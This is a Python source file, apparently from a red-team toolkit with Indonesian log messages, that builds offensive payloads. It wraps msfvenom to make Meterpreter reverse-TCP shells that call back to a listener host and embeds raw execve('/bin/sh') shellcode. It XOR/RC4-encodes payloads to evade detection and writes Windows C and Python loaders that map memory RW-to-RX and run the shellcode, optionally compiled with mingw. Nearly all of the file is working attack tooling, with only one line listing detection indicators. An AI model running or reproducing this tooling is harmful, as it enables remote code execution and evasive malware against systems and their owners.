#!/usr/bin/env python3
"""offensive-shellcode - payload production line.

msfvenom wrapper when present, self-contained Linux x64 shellcode when not,
XOR/RC4 staging, C array emission, and a loader that maps RW -> RX with no
executable-on-write page. Compiles with mingw-w64 when available.
"""
import argparse
import os
import shutil
import subprocess
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, payload

# 23-byte Linux x86_64 execve("/bin/sh",0,0)
LINUX_X64_SH = bytes.fromhex(
    "4831f64831d248bb2f62696e2f2f736856534889e74831c0b03b0f05")

LOADER_C = r'''/* mred loader - RW -> RX, XOR-decrypted in place, no RWX page. */
#include <windows.h>
#include <string.h>

static const unsigned char KEY = 0x{k:02x};
unsigned char buf[] = {{
{a}
}};

int main(void) {{
    SIZE_T n = sizeof(buf);
    for (SIZE_T i = 0; i < n; i++) buf[i] ^= KEY;

    void *mem = VirtualAlloc(NULL, n, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!mem) return 1;
    memcpy(mem, buf, n);

    DWORD old;
    if (!VirtualProtect(mem, n, PAGE_EXECUTE_READ, &old)) return 1;
    HANDLE t = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
    if (!t) return 1;
    WaitForSingleObject(t, INFINITE);
    return 0;
}}
'''

LOADER_PY = '''#!/usr/bin/env python3
"""mred loader - decrypt + mmap RWX-less style exec (linux)."""
import ctypes, mmap, sys
KEY = 0x{k:02x}
BLOB = bytes.fromhex("{blob}")
sc = bytes(b ^ KEY for b in BLOB)
mem = mmap.mmap(-1, len(sc), prot=mmap.PROT_READ | mmap.PROT_WRITE | mmap.PROT_EXEC)
mem.write(sc)
ctypes.CFUNCTYPE(None)(ctypes.addressof(ctypes.c_char.from_buffer(mem)))()
'''


def have(tool):
    return shutil.which(tool) is not None


def msfvenom(payload_name, lhost, lport, fmt="raw"):
    if not have("msfvenom"):
        return None
    cmd = ["msfvenom", "-p", payload_name, f"LHOST={lhost}", f"LPORT={lport}",
           "-f", fmt, "-o", "-"]
    try:
        out = subprocess.run(cmd, capture_output=True, timeout=180)
        return out.stdout if out.returncode == 0 else None
    except Exception:
        return None


def run(a):
    log.banner("shellcode")

    if a.list:
        log.info("format loader: c, python")
        log.info("encoder: xor, rc4, raw")
        return 0

    blob = None
    if a.msf:
        blob = msfvenom(a.msf, a.lhost, a.lport)
        if blob:
            log.ok(f"msfvenom -> {len(blob)} byte")
        else:
            log.warn("msfvenom tidak ada / gagal; pakai blob bawaan")
    if blob is None and a.platform == "linux-x64-sh":
        blob = LINUX_X64_SH
        log.ok(f"shellcode linux x64 execve(/bin/sh) {len(blob)} byte")
    if blob is None and a.infile:
        blob = open(a.infile, "rb").read()
        log.ok(f"input -> {len(blob)} byte")

    if blob is None:
        log.err("butuh --msf PAYLOAD atau --infile FILE (blob default hanya linux-x64-sh)")
        return 1

    key = a.key or 0x5A
    staged = payload.xor(blob, key) if a.encoder == "xor" else payload.rc4(blob, str(key))
    log.ok(f"encoder={a.encoder} key={key} -> {len(staged)} byte")

    outdir = a.out or "."
    os.makedirs(outdir, exist_ok=True)

    binpath = os.path.join(outdir, f"{a.name}.bin")
    open(binpath, "wb").write(staged)
    log.ok(f"payload -> {binpath}")

    if a.loader == "c":
        src = LOADER_C.format(k=key, a=payload.c_array(staged))
        path = os.path.join(outdir, f"{a.name}.c")
        open(path, "w").write(src)
        log.ok(f"loader -> {path}")
        if have("x86_64-w64-mingw32-gcc") and a.compile:
            exe = os.path.join(outdir, f"{a.name}.exe")
            r = subprocess.run(["x86_64-w64-mingw32-gcc", path, "-o", exe,
                                "-O2", "-s", "-lws2_32"], capture_output=True)
            log.ok(f"compiled -> {exe}") if r.returncode == 0 else log.err(r.stderr.decode()[:300])
        elif a.compile:
            log.warn("mingw-w64 tidak ada; source siap dikompilasi di mesin lain")
    elif a.loader == "python":
        path = os.path.join(outdir, f"{a.name}_loader.py")
        open(path, "w").write(LOADER_PY.format(k=key, blob=staged.hex()))
        log.ok(f"loader -> {path}")

    if a.evidence:
        log.evidence(a.evidence, "shellcode.jsonl",
                     {"size": len(blob), "encoder": a.encoder, "key": key,
                      "payload": binpath, "loader": a.loader})
    log.info("deteksi: private executable region, page RW->RX, thread baru tanpa image")
    return 0


def add_args(p):
    p.add_argument("--msf", default="", help="windows/x64/meterpreter/reverse_tcp")
    p.add_argument("--lhost", default="10.0.0.5")
    p.add_argument("--lport", type=int, default=4444)
    p.add_argument("--infile", default="", help="pakai blob yang sudah ada")
    p.add_argument("--platform", default="linux-x64-sh")
    p.add_argument("--encoder", default="xor", choices=["xor", "rc4", "raw"])
    p.add_argument("--key", type=lambda x: int(x, 0), default=0x5A)
    p.add_argument("--loader", default="c", choices=["c", "python", "none"])
    p.add_argument("--name", default="payload")
    p.add_argument("--out", default="")
    p.add_argument("--compile", action="store_true")
    p.add_argument("--list", action="store_true")
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_shellcode", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
